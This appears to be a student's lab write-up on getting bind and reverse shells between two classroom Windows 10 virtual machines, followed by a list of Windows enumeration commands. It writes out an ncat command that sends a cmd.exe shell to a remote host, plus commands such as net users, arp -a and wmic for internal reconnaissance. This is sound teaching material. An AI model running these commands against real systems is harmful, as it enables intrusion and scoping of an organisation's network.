# Introduction 

We focused on learning how to test how threat actors obtain a shell on a remote computer. We had to use our Windows 10 virtual machine and use Linux to get started on this lab assignment. We then had to switch back and forth on who wanted to be the attacker and who wanted to be the victim. The victim was Alice and the attacker was Eve. When having our Windows 10 IP address it would be in the 10.0.16.XXX range.
 
![ppshell](https://user-images.githubusercontent.com/113706426/194161081-0371adf9-6b1f-4f9c-b2b3-dd91c381b168.png)

# Preparation 

I and my partner then had to take notes on each other IP's. We even had to make sure both of our firewalls were disabled for this to work or else this would cause an error when run.

![image](https://user-images.githubusercontent.com/113706426/194161420-cda97299-9798-45ba-b5f7-0f92fa1e7ae9.png)

# Alice Commands and Lab Preparation
Alice would type in these commands so that Eve could attack Alice's virtual machine. 

![image](https://user-images.githubusercontent.com/113706426/194161767-b68062f8-9036-4cb4-bcbe-bac3c6fd660d.png)

# Eve Commands
Eve would type in these commands to get into Alice's virtual machine and attack it. 

![image](https://user-images.githubusercontent.com/113706426/194162044-3caccc68-f364-4bf2-9c7a-98538502f26a.png)

(Eve would have to type in Alice's IP instead of X's) 

After running that command you would end up with this output 
* Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

c:\Program Files\Nmap>

Eve would then be logged into Alice's system and can type commands as if she was sitting in front of Alice’s computer. 

`ipconfig /all`

This command should display the IP address of Alice's system.

# Reverse Shell

The objective the reverse shell is to learn how attackers can bypass firewalls when there is no direct communication from the attacker’s computer to the victim’s computer.

# Scenario 
Alice is going to be behind a firewall so eve can't connect directly to her computer.

# Preparation 
Alice is going to have to change the Windows 10 Network Adapter and set it back to the *LAN* segment. 

Then Alice is going to have to enable the Windows 10 firewall. 

![image](https://user-images.githubusercontent.com/113706426/194164332-970992cf-3995-4918-b42f-80864bc548c5.png)


Eve is then going to have to keep the Windows 10 Network Adapter on the NETSEC-WAN segment. 

![image](https://user-images.githubusercontent.com/113706426/194164431-5452a20a-9b77-4d1e-8275-cf689bea7e81.png)


# Starting the Lab
This is the start of the 2nd part of the lab. 

# Alice Command
Alice: `ncat -vv X.X.X.X 8080 -e cmd.exe`

When typing in the command  Eve should see something like this on her screen:

Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

c:\Program Files\Nmap>

You can check this by typing:

`ipconfig. `

This should print the IP address of Alice's computer. 

Other Commands 
 Get the list of local users
`net users`

 Enumerate other hosts
`net view`

 Enumerate users on the domain
net users /DOMAIN

List running processes
`tasklist`

 List of services
`tasklist /svc`

 hosts communicated with
 allows enumeration of the internal systems without
 special tools like nmap
`arp -a`

 After getting arp -a and the IP Addresses
 See if you can run remote commands as the user
 Replace IP_ADDRESS with a real IP address from the
 command above.
`tasklist /s IP_ADDRESS`

 Get installed software versions
 WMIC commands may take a few seconds to show output
`wmic product get name, version, installlocation`

 Running process details
`wmic process`

 OS Details
`wmic os`

 User account details
`wmic useraccount`

 Detailed host information
`systeminfo` 

All of these commands that we ran in this lab is part of the process of enumeration. If an attacker can run these types of arbitrary commands, they are beginning the process of scoping out your organization.  




     






       